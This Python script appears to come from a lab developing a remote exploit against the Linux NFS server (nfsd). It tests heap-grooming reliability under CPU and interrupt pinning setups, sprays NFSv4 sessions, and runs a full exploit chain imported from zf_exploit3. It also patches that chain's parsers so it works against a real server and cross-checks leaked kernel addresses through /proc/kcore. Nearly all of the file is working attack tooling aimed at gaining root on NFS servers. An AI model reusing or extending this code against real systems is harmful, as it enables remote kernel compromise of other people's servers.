#!/usr/bin/env python3
"""fin_quill.py -- decisive run on inst-1 (port 2223): the MINIMAL pinning a
remote-only attacker can achieve, then the full zero-oracle chain.

Why this file exists
  The page hunt (a run >= 3 of the armed session's own 14-gid group_infos in
  the page after its slot page) is 0/262 victims on inst-1 unpinned (4 vCPU).
  With EVERYTHING pinned to CPU 0 (nfsd kthreads, kworkers, ksoftirqd, mountd,
  rpcbind, all writable IRQs, client taskset) plus a 100 x 42-slot warm-up it
  was 20.0% run3 / 10.0% joint@0xDE0 / 45.0% joint over all adjacent anchors
  (36/80, pd_nova_q1_final.json).  A remote attacker cannot pin the SERVER, so
  the question is which subset of that configuration it can actually reach.

Cells (one fresh boot each, 100-session warm-up, pre=48, 42 slots, n>=40,
      kcore ground truth through pd_nova.Finder2 + rate_kestrel.page_metrics):
  none  nothing pinned (same-boot control; 0/262 is the historic baseline)
  a     client taskset -c 0 only
  b     client + every writable IRQ -> CPU 0
  c     client + the nfsd kthreads -> CPU 0
  d     client + IRQs + nfsd + kworkers + ksoftirqd + rpc.mountd/rpcbind
        (the 45% configuration; control)
  e     the nfsd kthreads alone (client NOT pinned): is the client pin doing
        anything at all?

Modes
  rate  --cfg d --n 40 --warm 100 --pre 48 --json out.json
  chain --cfg b --warm 100 [--no-trigger] --json out.json   (zero-oracle chain;
        zf_exploit3.Chain is imported, subclassed and never modified)
  kcorex --json chain.json      (SEPARATE process: kcore cross-check of the
        blob-derived addresses; never part of the chain's control flow)
  pin --cfg d / pin --cfg none  (apply + report, diagnostic)

Instrument only: nothing here is part of the exploit.  The chain path
(zf_exploit3) installs its own audit hook and refuses /proc/kcore.
"""
import argparse
import json
import os
import re
import socket
import struct
import subprocess
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
sys.path.insert(0, HERE)
sys.path.insert(0, ROOT)

import rate_kestrel as RK                                        # noqa: E402
import pd_nova as PN                                             # noqa: E402  (installs Finder2)


def L(msg=""):
    if os.environ.get("TF_QUIET", "0") in ("1", "yes", "true"):
        return
    print(msg, flush=True)


def now():
    return time.strftime("%H:%M:%S")


# --------------------------------------------------------------------- pinning
NCPU = os.cpu_count() or 4
ALL_CPUS = ",".join(str(i) for i in range(NCPU))
CFG = {
    "none": dict(client=False, irq=False, nfsd=False, misc=False),
    "a":    dict(client=True,  irq=False, nfsd=False, misc=False),
    "b":    dict(client=True,  irq=True,  nfsd=False, misc=False),
    "c":    dict(client=True,  irq=False, nfsd=True,  misc=False),
    "d":    dict(client=True,  irq=True,  nfsd=True,  misc=True),
    "e":    dict(client=False, irq=False, nfsd=True,  misc=False),
}
MISC_RE = re.compile(r"^(kworker|ksoftirqd|rcu_|rcuc|migration|rpc\.|rpcbind|"
                     r"rpciod|nfsdcltrack|nfsdcld|lockd|watchdog|kblockd|"
                     r"kcompactd|kswapd|kthreadd|jbd2|irq/)")


def _wr(path, val):
    try:
        with open(path, "w") as fh:
            fh.write(val)
        return True
    except OSError:
        return False


def _rd(path):
    try:
        with open(path) as fh:
            return fh.read().strip()
    except OSError:
        return None


def _comm(pid):
    return _rd("/proc/%d/comm" % pid) or ""


def pids_by(regex=None, exact=()):
    out = []
    for d in os.listdir("/proc"):
        if not d.isdigit():
            continue
        p = int(d)
        if p == os.getpid():
            continue
        c = _comm(p)
        if (regex and regex.search(c)) or c in exact:
            out.append((p, c))
    return out


def set_aff(pids, cpu):
    ok = []
    for p, c in pids:
        try:
            os.sched_setaffinity(p, {cpu})
            ok.append((p, c))
        except OSError:
            pass
    return ok


def irq_pin(cpu=None):
    """cpu=None restores '0-<n-1>'."""
    took, stuck = [], []
    base = "/proc/irq"
    for d in sorted(os.listdir(base), key=lambda x: (len(x), x)):
        p = os.path.join(base, d, "smp_affinity_list")
        if not os.path.exists(p):
            continue
        want = ALL_CPUS if cpu is None else str(cpu)
        if not _wr(p, want):
            stuck.append("%s(nowrite)" % d)
            continue
        got = _rd(p)
        if got == want:
            took.append(d)
        else:
            stuck.append("%s(%s,%s)" % (d, _virtio_name(d), got))
    return dict(took=len(took), irqs=took, stuck=stuck)


def _virtio_name(irq):
    d = "/proc/irq/%s" % irq
    try:
        names = os.listdir(d)
    except OSError:
        return irq
    for f in names:
        if f.startswith("virtio") or f.startswith("eth"):
            return f
    return irq


def cpu_of(pids):
    out = {}
    for p, c in pids:
        a = _rd("/proc/%d/status" % p) or ""
        m = re.search(r"Cpus_allowed_list:\s*(\S+)", a)
        out.setdefault(c, set()).add(m.group(1) if m else "?")
    return {k: sorted(v) for k, v in out.items()}


def apply_cfg(name, log=L):
    """Leave the box in exactly the state of cell `name` (restore, then apply)."""
    cfg = CFG[name]
    st = dict(cfg=name, ncpu=NCPU)
    # 1. restore everything first (a previous cell may have left it pinned)
    pr = irq_pin(None)
    st["restore_irq_stuck"] = pr["stuck"]
    for p, c in pids_by(MISC_RE, ("nfsd",)):
        try:
            os.sched_setaffinity(p, set(range(NCPU)))
        except OSError:
            pass
    # 2. client (this process; a remote attacker can always pin itself)
    if cfg["client"]:
        os.sched_setaffinity(0, {0})
        st["client"] = _rd("/proc/self/status").split("Cpus_allowed_list:")[1].split()[0]
        for t in os.listdir("/proc/self/task"):
            try:
                os.sched_setaffinity(int(t), {0})
            except OSError:
                pass
    else:
        st["client"] = ",".join(map(str, sorted(os.sched_getaffinity(0))))
    # 3. IRQs
    if cfg["irq"]:
        st["irq"] = irq_pin(0)
    # 4. nfsd kthreads (the node/threading kthreads share the name "nfsd")
    if cfg["nfsd"]:
        got = set_aff([x for x in pids_by(exact=("nfsd",))], 0)
        st["nfsd_pinned"] = len(got)
        st["nfsd_cpus"] = cpu_of(got)
    # 5. the rest of the kernel's work queues + the rpc daemons
    if cfg["misc"]:
        pat = re.compile(r"^(kworker|ksoftirqd|rpc\.|rpcbind|rpciod|"
                         r"nfsdcltrack|nfsdcld|lockd|jbd2|kblockd)")
        got = set_aff([x for x in pids_by(pat)], 0)
        st["misc_pinned"] = len(got)
        st["misc_cpus"] = cpu_of(got)
    # 6. what is left where (evidence)
    st["nfsd_now"] = cpu_of(pids_by(exact=("nfsd",)))
    st["softirq_now"] = cpu_of(pids_by(exact=("ksoftirqd/0", "ksoftirqd/1",
                                             "ksoftirqd/2", "ksoftirqd/3")))
    if log:
        log("[pin] %s -> %s" % (name, json.dumps(st, sort_keys=True)))
    return st


def verify_flow_cpu(host, port, log=L):
    """Which CPU does nfsd run this flow on?  A NULL RPC is handled by one nfsd
    thread; read /proc/<pid>/stat's processor field for all nfsd threads."""
    import watch_agent as W
    before = {p: _rd("/proc/%d/stat" % p) for p, _ in pids_by(exact=("nfsd",))}
    try:
        W.RPC(host, port).call(b"")          # NULLPROC
    except Exception as exc:                  # noqa: BLE001
        log("[flow] NULLPROC failed: %r" % (exc,))
        return {}
    time.sleep(0.2)
    moved = {}
    for p, old in before.items():
        new = _rd("/proc/%d/stat" % p) or ""
        if new != old:
            f = new.rsplit(")", 1)[-1].split()
            try:
                moved[p] = int(f[36])
            except (IndexError, ValueError):
                pass
    log("[flow] nfsd thread(s) that served the last RPC: cpu %s"
        % (sorted(moved.values()) or "?"))
    return {"served_cpu": sorted(moved.values())}


# ------------------------------------------------------------------- warm-up
def warm(lab, n, log=L):
    t0, r0 = time.time(), lab.rpc
    made = 0
    for _ in range(n):
        ps, mr = lab.csess(42, ngids=PN.NG)
        if mr < 42:
            log("[warm] DRC cap after %d sessions (granted %d)" % (made, mr))
            break
        made += 1
    log("[warm] %d x 42-slot sessions (%d slots, %d GIs) %.1fs rpc=%d"
        % (made, made * 42, made * 42 * PN.NG, time.time() - t0, lab.rpc - r0))
    return made


# ------------------------------------------------------------------ rate mode
def agg_rows(rows):
    n = len(rows)

    def rate(pred):
        k = sum(1 for r in rows if pred(r))
        return k, n, RK.pct(k, n) if n else "-"
    out = dict(n=n)
    for name, pred in (
            ("anchor", lambda r: r["anchor"]),
            ("run3", lambda r: r["run3"]),
            ("joint", lambda r: r["joint"]),
            ("run3_w", lambda r: r["run3_w"]),
            ("vote2_w", lambda r: r["vote2_w"]),
            ("joint_w", lambda r: r["joint_w"])):
        k, _, s = rate(pred)
        out[name] = dict(k=k, n=n, ci=s)
    return out


def mode_rate(a):
    st = apply_cfg(a.cfg)
    flow = verify_flow_cpu(a.host, a.port)
    lab = RK.Lab(a)
    out = dict(cfg=a.cfg, pin=st, flow=flow, warm=0, pre=a.pre,
               nslots=a.nslots, rows=[], agg=None)
    if a.warm:
        out["warm"] = warm(lab, a.warm)
    t0, r0 = time.time(), lab.rpc
    fails = 0
    while len(out["rows"]) < a.n and fails < 10:
        i = len(out["rows"])
        try:
            row, s, m, anchors = PN.measure_one(lab, pre=a.pre, nslots=a.nslots,
                                                nexh=0, arm=0, recycle=False)
        except RK.DRC as exc:
            L("[rate %s] DRC at %d: %r" % (a.cfg, i, exc))
            break
        except (OSError, RuntimeError, ValueError, struct.error) as exc:
            fails += 1
            L("[rate %s] ABORT %r (%d/10)" % (a.cfg, exc, fails))
            time.sleep(0.3)
            continue
        out["rows"].append(row)
        L("[rate %s %02d] phase=%-7s anchors=%d run3=%s joint=%s WIDE run3=%s "
          "joint=%s vote2=%s gi_conc=%d %.2fs"
          % (a.cfg, i, row["phase"], row["anchors"], int(row["run3"]),
             int(row["joint"]), int(row["run3_w"]), int(row["joint_w"]),
             int(row["vote2_w"]), row["gi_conc"], row["secs"]))
        out["agg"] = agg_rows(out["rows"])
        out["rpc"] = lab.rpc - r0
        out["secs"] = round(time.time() - t0, 1)
        if a.json:
            with open(a.json, "w") as fh:
                json.dump(out, fh, indent=1, default=RK._js)
    out["agg"] = agg_rows(out["rows"])
    out["rpc"] = lab.rpc - r0
    out["secs"] = round(time.time() - t0, 1)
    g = out["agg"]
    L("[rate %s] n=%d anchors=%d(%s) run3=%d(%s) joint=%d(%s) | WIDE run3=%d(%s)"
      " vote2=%d joint=%d(%s) | warm=%d rpc=%d %.0fs"
      % (a.cfg, g["n"], g["anchor"]["k"], g["anchor"]["ci"],
         g["run3"]["k"], g["run3"]["ci"], g["joint"]["k"], g["joint"]["ci"],
         g["run3_w"]["k"], g["run3_w"]["ci"], g["vote2_w"]["k"],
         g["joint_w"]["k"], g["joint_w"]["ci"], out["warm"], out["rpc"],
         out["secs"]))
    if a.json:
        with open(a.json, "w") as fh:
            json.dump(out, fh, indent=1, default=RK._js)
    return 0 if g["n"] == a.n else 1


# ----------------------------------------------------------------- chain mode
def xdr_shim(Z):
    """Make zf_exploit3.py's WIRE parsing big-endian.

    zf_exploit3.py does `d32, q64 = C2.d32, C2.q64` (line 250) and chain2.d32
    is `struct.unpack_from("<I", ...)` (chain2.py:175-177), i.e. LITTLE-endian.
    XDR is big-endian, so the shipped file cannot bootstrap against a real nfsd:
    measured, its first CREATE_SESSION(42) is granted maxresp_cached=100 and the
    file reads 1677721600 = 0x64000000, aborting at 0.0 s.  The same helper is
    also used for NATIVE-endian kernel structs inside a leaked blob (parse_slot:
    sl_seqid/sl_status/cr_uid), which must stay little-endian, so the fix is
    applied per call site: only the XDR readers are replaced.  Nothing in
    zf_exploit3.py / chain2.py is modified; the replacements below are this
    file's own code, installed on the imported module object.
    """
    import struct

    def u32(b, o):
        return struct.unpack_from(">I", b, o)[0]

    def P(x):
        return struct.pack(">I", x & 0xFFFFFFFF)

    def recv(self):
        data, last = b"", False
        while not last:
            h = self.s.recv(4)
            if len(h) < 4:
                return None, b"", b""
            n = struct.unpack(">I", h)[0]
            last, n, part = bool(n & 0x80000000), n & 0x7FFFFFFF, b""
            while len(part) < n:
                got = self.s.recv(n - len(part))
                if not got:
                    return None, b"", b""
                part += got
            data += part
        self.full = data
        if len(data) < 24 or data[4:8] != P(1) or data[8:12] != P(0):
            return "rpc_reject", b"", data
        off = 20 + ((u32(data, 16) + 3) // 4) * 4
        if off + 8 > len(data):
            return None, b"", data
        if u32(data, off) != 0:
            return "accept_stat_%d" % u32(data, off), b"", data
        return u32(data, off + 4), data[off + 4:], data

    def create_session(self, cached, maxreqs, label="create_session"):
        if self.cid is None:
            self.exchange_id()
        self.csseq += 1
        st, body, _f = self.call([Z.build_create_session(self.cid, self.csseq,
                                                         cached, maxreqs)],
                                 label=label)
        st2, ops = Z.walk(body)
        Z.need(bool(ops) and not ops[0][1],
               "CREATE_SESSION(cached=%d,maxreqs=%d) failed (%s/%s)",
               cached, maxreqs, st, st2)
        o = ops[0][2]
        sid = body[o:o + 16]
        self.sids.append(sid)
        return sid, u32(body, o + 36), u32(body, o + 44)

    def export_fh(self, carrier):
        self.seq += 1
        _st, body, _f = self.call([Z.op_sequence(carrier, self.seq, 0, 0),
                                   P(Z.OP_PUTROOTFH)]
                                  + [P(Z.OP_LOOKUP) + Z.opaque(x) for x in Z.EXPORT]
                                  + [P(Z.OP_GETFH)], cred=Z.cred_unix(0, 0),
                                  label="export_fh")
        fh = next((body[o + 4:o + 4 + u32(body, o)] for n, s, o in Z.walk(body)[1]
                   if n == Z.OP_GETFH and not s), None)
        Z.need(fh is not None, "export %r not found", b"/".join(Z.EXPORT))
        return fh

    def lookup_fh(self, carrier, dirfh, name):
        self.seq += 1
        _st, body, _f = self.call([Z.op_sequence(carrier, self.seq, 0, 0),
                                   P(Z.OP_PUTFH) + Z.opaque(dirfh),
                                   P(Z.OP_LOOKUP) + Z.opaque(name),
                                   P(Z.OP_GETFH)], cred=Z.cred_unix(0, 0),
                                  label="lookup_fh")
        return next((body[o + 4:o + 4 + u32(body, o)] for n, s, o in Z.walk(body)[1]
                     if n == Z.OP_GETFH and not s), None)

    def read_proof(host, port, stats, name=None):
        name = name if name is not None else Z.PROOF
        c = Z.Client(host, port, stats, "proof")
        try:
            carrier, _c, _m = c.create_session(Z.MAXRESP_CACHED, 4)
            c.reclaim_complete(carrier)
            fh = c.lookup_fh(carrier, c.export_fh(carrier), name)
            if not fh:
                return None
            _st, sid = c.open_fh(carrier, fh, c.cid, b"proof")
            if not sid:
                return None
            c.seq += 1
            _st2, body, _f = c.call([Z.op_sequence(carrier, c.seq, 0, 0),
                                     Z.op_read(sid)],
                                    cred=Z.cred_unix(0, 0), label="read")
            out = []
            for n, s, o in Z.walk(body)[1]:
                if n == Z.OP_READ and not s and o + 12 <= len(body):
                    ln = u32(body, o + 8)
                    out.append(body[o + 12:o + 12 + ln])
            return b"".join(out)
        except (OSError, Z.Abort, Z.C2.Refuse):
            return None
        finally:
            c.t.close()

    def open_fh(self, carrier, fh, clid, owner):
        self.seq += 1
        _st, body, _f = self.call([Z.op_sequence(carrier, self.seq, 0, 0),
                                   P(Z.OP_PUTFH) + Z.opaque(fh),
                                   Z.op_open(clid, owner)],
                                  cred=Z.cred_unix(0, 0), label="open")
        st, ops = Z.walk(body)
        for n, s, o in ops:
            if n == Z.OP_OPEN:
                return st, (None if s or o + 20 > len(body) else body[o + 4:o + 20])
        return st, None

    # Client.seq starts at 1 and is pre-incremented before every SEQUENCE, so
    # the first SEQUENCE on a fresh session would carry seqid 2 -> 10063
    # (measured: RECLAIM_COMPLETE -> 10063, then "export not found" at 0.0 s).
    _cinit = Z.Client.__init__

    def cinit(self, *a, **kw):
        _cinit(self, *a, **kw)
        self.seq = 0                    # slot 0 of a fresh session answers 1

    import nfs2root_final as _F
    Z.walk = _F.walk                    # authoritative BE COMPOUND4res parser
    Z.Client.__init__ = cinit
    Z.Transport.recv = recv
    Z.Client.create_session = create_session
    Z.Client.open_fh = open_fh
    Z.Client.export_fh = export_fh
    Z.Client.lookup_fh = lookup_fh
    Z.read_proof = read_proof
    L("[shim] zf_exploit3 wire parsers replaced with big-endian versions "
      "(chain2.d32 is LE); kernel-struct reads keep d32")


def mode_smoke(a):
    """Wire-only smoke test of the shim (no heap games): exchange_id,
    CREATE_SESSION(100,42), RECLAIM_COMPLETE, export fh, LOOKUP + GETFH, OPEN,
    READ, and one mark/probe round on a 42-slot session."""
    import zf_exploit3 as Z
    xdr_shim(Z)
    st = apply_cfg(a.cfg)
    stats = {}
    c = Z.Client(a.host, a.port, stats, "smoke")
    cid = c.exchange_id()
    L("[smoke] clientid=%016x" % cid)
    sid, cached, reqs = c.create_session(100, 42)
    L("[smoke] CREATE_SESSION sid=%s cached=%d maxreqs=%d" % (sid.hex(), cached, reqs))
    L("[smoke] RECLAIM_COMPLETE -> %s" % (c.reclaim_complete(sid),))
    fh = c.export_fh(sid)
    L("[smoke] export fh=%s (%d B)" % (fh.hex(), len(fh)))
    f2 = c.lookup_fh(sid, fh, b"LISEZMOI.txt")
    L("[smoke] lookup LISEZMOI.txt -> %s" % (f2.hex() if f2 else None,))
    if f2:
        stt, sidd = c.open_fh(sid, f2, c.cid, b"smoke")
        L("[smoke] OPEN -> %s stateid=%s" % (stt, sidd.hex() if sidd else None))
        if sidd:
            c.seq += 1
            s3, body, _ = c.call([Z.op_sequence(sid, c.seq, 0, 0),
                                  Z.op_read(sidd, 0, 64)],
                                 cred=Z.cred_unix(0, 0), label="read")
            ok = [(n, s, o) for n, s, o in Z.walk(body)[1] if n == Z.OP_READ]
            L("[smoke] READ ops=%s bodylen=%d" % (ok, len(body)))
            if ok and not ok[0][1]:
                o = ok[0][2]
                L("[smoke] READ data=%r" % (body[o + 12:o + 12 + struct.unpack_from(">I", body, o + 8)[0]],))
    # mark/probe: slot 0 mark with a 21-byte tag, then probe slot 1
    ident = Z.make_ident(1, tag="smk")
    for i in range(42):
        c.sequence(sid, 1, 0, i, cred=Z.cred_unix(ident.uid(i), 0, ident.gids(i)),
                   label="prime")
    r = c.sequence(sid, 2, 1, 0, tag=Z.build_mark(), cred=Z.cred_null(), label="mark")
    L("[smoke] mark slot0 -> %s" % (Z.status_name(r[0]),))
    hits = []
    for i in range(1, 42):
        st4 = c.sequence(sid, Z.MARKSEQ, 1, i, label="probe")[0]
        if st4 == Z.E_REP_TOO_BIG_TO_CACHE:
            hits.append(i)
    L("[smoke] probes answering 10067 (marked successor): %s ; stats=%s"
      % (hits, stats))
    c.t.close()
    if a.json:
        with open(a.json, "w") as fh_:
            json.dump(dict(pin=st, cached=cached, reqs=reqs, cid="%016x" % cid,
                           hits=hits, stats=stats), fh_, indent=1, default=str)
    return 0


def mode_chain(a):
    import zf_exploit3 as Z
    xdr_shim(Z)
    st = apply_cfg(a.cfg)
    st = apply_cfg(a.cfg)
    flow = verify_flow_cpu(a.host, a.port)
    knobs = dict(pre_spray=a.pre, victim_slots=42, reclaim_shape="split",
                 slide_profile="default", arm_off=a.arm_off)
    for kv in a.zopt:
        k, _, v = kv.partition("=")
        if v.lower() in ("true", "false"):
            knobs[k] = v.lower() == "true"
        else:
            try:
                knobs[k] = int(v, 0)
            except ValueError:
                knobs[k] = v
    if a.no_trigger:
        knobs["no_trigger"] = True
    p = Z.make_params(a.host, a.port, **knobs)

    class WarmChain(Z.Chain):
        """zf_exploit3.Chain + the 100 x 42-slot warm-up inserted right after
        the bootstrap (so it precedes the slide hunt, which is itself a groom)
        and a recorder for the last 4096-byte window (for the kcorex check)."""

        warm_n = 0

        def p0(self):
            super().p0()
            if self.warm_n:
                self.warm_sessions(self.warm_n)

        def warm_sessions(self, n):
            t0 = time.time()
            made = 0
            for i in range(n):
                sid, cached, reqs = self.cn.create_session(
                    self.p.maxresp_cached, self.p.victim_slots, "warm")
                if reqs < self.p.victim_slots:
                    self.log("[warm] DRC cap after %d session(s) (maxreqs=%d)",
                             made, reqs)
                    break
                ident = Z.make_ident(1000 + i, tag="w%04d" % i)
                self.prime_victim(sid, self.p.victim_slots, ident)
                made += 1
            self.rd["warm"] = made
            self.log("[warm] %d x %d-slot sessions (%d GIs) in %.1fs",
                     made, self.p.victim_slots, made * self.p.victim_slots * Z.NGIDS,
                     time.time() - t0)

        def do_replay(self, *args, **kw):
            blob, sq = super().do_replay(*args, **kw)
            if blob:
                self.rd["last_blob"] = blob.hex()
                self.rd["last_replay"] = dict(win_base="%#x" % (self.win_base or 0),
                                              succ_off=self.succ_off,
                                              slot_page="%#x" % (self.slot_page or 0))
            return blob, sq

        def summary(self):
            super().summary()
            self.rd["pinning"] = st
            self.rd["flow"] = flow
            v = self.rd.get("phases", {})
            L("[chain] addresses: slide=%s page=%s A=%s win_base=%s succ_off=%s"
              % (("%#x" % self.slide) if self.slide is not None else "?",
                 (v.get("4") or {}).get("page", "?"),
                 (v.get("4") or {}).get("A", "?"),
                 ("%#x" % self.win_base) if self.win_base else "?",
                 ("%#x" % self.succ_off) if self.succ_off is not None else "?"))

    ch = WarmChain(p)
    ch.warm_n = a.warm
    try:
        rc = ch.run()
    finally:
        try:
            ch.cn.t.close()
        except Exception:                                       # noqa: BLE001
            pass
        if a.json:
            ch.rd["pinning"] = st
            ch.rd["flow"] = flow
            with open(a.json, "w") as fh:
                json.dump(ch.rd, fh, indent=1, default=str)
    L("[chain] rc=%d pass=%s error=%s" % (rc, ch.rd.get("pass_"),
                                          ch.rd.get("error")))
    return rc


# ---------------------------------------------------------------- kcore check
def mode_kcorex(a):
    """SEPARATE process: verify the chain's blob-derived addresses against
    /proc/kcore ground truth.  Never called by the chain."""
    with open(a.json) as fh:
        rd = json.load(fh)
    kc = PN.KCore()
    rep = dict(json=a.json, pass_=rd.get("pass_"), phases=rd.get("phases", {}))
    blob = bytes.fromhex(rd.get("last_blob") or "")
    win_base = int((rd.get("last_replay") or {}).get("win_base", "0"), 16)
    succ_off = (rd.get("last_replay") or {}).get("succ_off")
    slot_page = int((rd.get("last_replay") or {}).get("slot_page", "0"), 16)
    rep["win_base"] = "%#x" % win_base
    rep["slot_page"] = "%#x" % slot_page
    # 1. the blob's absolute base: kcore[win_base:win_base+4096] == blob?
    if blob and win_base:
        try:
            img = kc.read(win_base, 4096)
        except (ValueError, OSError) as exc:
            rep["base_check"] = "unreadable: %r" % (exc,)
            img = None
        if img is not None:
            same = sum(1 for x, y in zip(img, blob) if x == y)
            first = next((i for i, (x, y) in enumerate(zip(img, blob))
                          if x != y), None)
            rep["base_check"] = dict(equal_bytes=same, of=len(blob),
                                     frac=round(same / len(blob), 3),
                                     first_diff=first,
                                     head_kcore=img[:16].hex(),
                                     head_blob=blob[:16].hex())
            # the 0x60 slot grid inside the leaked page
            rep["kcore_page_kind"] = PN.W.page_kind_of(img, {})[0]
    # 2. the victim's session object and the page the blob claims
    sid_hex = (rd.get("phases", {}).get("1") or {}).get("sid")
    if sid_hex:
        sid = bytes.fromhex(sid_hex)
        f2 = PN.Finder2(kc)
        sess = f2.find(sid, 42)
        rep["victim_session"] = ("%#x" % sess) if sess else None
        if sess:
            slots = PN.P.map_slots(kc, sess, 42)
            pages = sorted({x["page"] for x in slots})
            rep["slot_pages"] = ["%#x" % p for p in pages]
            rep["blob_page_in_slot_pages"] = ("%#x" % slot_page) in rep["slot_pages"]
            if succ_off is not None and win_base:
                rep["win_base_eq_page_plus_off"] = (
                    win_base == slot_page + succ_off + 0x47)
            # the record the chain armed: A/S/T from phase 4
            A = (rd.get("phases", {}).get("4") or {}).get("A")
            if A:
                A = int(A, 16)
                for nm, off in (("A", 0), ("S", 0x40), ("T", 0x80)):
                    try:
                        d = kc.read(A + off, 0x18)
                        rep["chunk_" + nm] = d.hex()
                    except (ValueError, OSError):
                        rep["chunk_" + nm] = "unreadable"
    L("[kcorex] %s" % json.dumps(rep, indent=1, sort_keys=True))
    if a.out:
        with open(a.out, "w") as fh:
            json.dump(rep, fh, indent=1, default=str)
    return 0


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("mode", choices=("rate", "chain", "kcorex", "pin",
                                     "smoke"))
    ap.add_argument("--cfg", default="d", choices=sorted(CFG))
    ap.add_argument("--host", default="10.0.3.50")
    ap.add_argument("--port", type=int, default=2049)
    ap.add_argument("--n", type=int, default=40)
    ap.add_argument("--pre", type=int, default=48)
    ap.add_argument("--nslots", type=int, default=42)
    ap.add_argument("--warm", type=int, default=0)
    ap.add_argument("--arm-off", dest="arm_off", type=lambda x: int(x, 0),
                    default=0xDE0)
    ap.add_argument("--no-trigger", action="store_true")
    ap.add_argument("--zopt", action="append", default=[],
                    help="extra zf_exploit3 parameter, key=value (repeatable)")
    ap.add_argument("--json")
    ap.add_argument("--out")
    a = ap.parse_args()
    if a.mode == "rate":
        return mode_rate(a)
    if a.mode == "smoke":
        return mode_smoke(a)
    if a.mode == "chain":
        return mode_chain(a)
    if a.mode == "kcorex":
        return mode_kcorex(a)
    apply_cfg(a.cfg)
    return 0


if __name__ == "__main__":
    sys.exit(main())
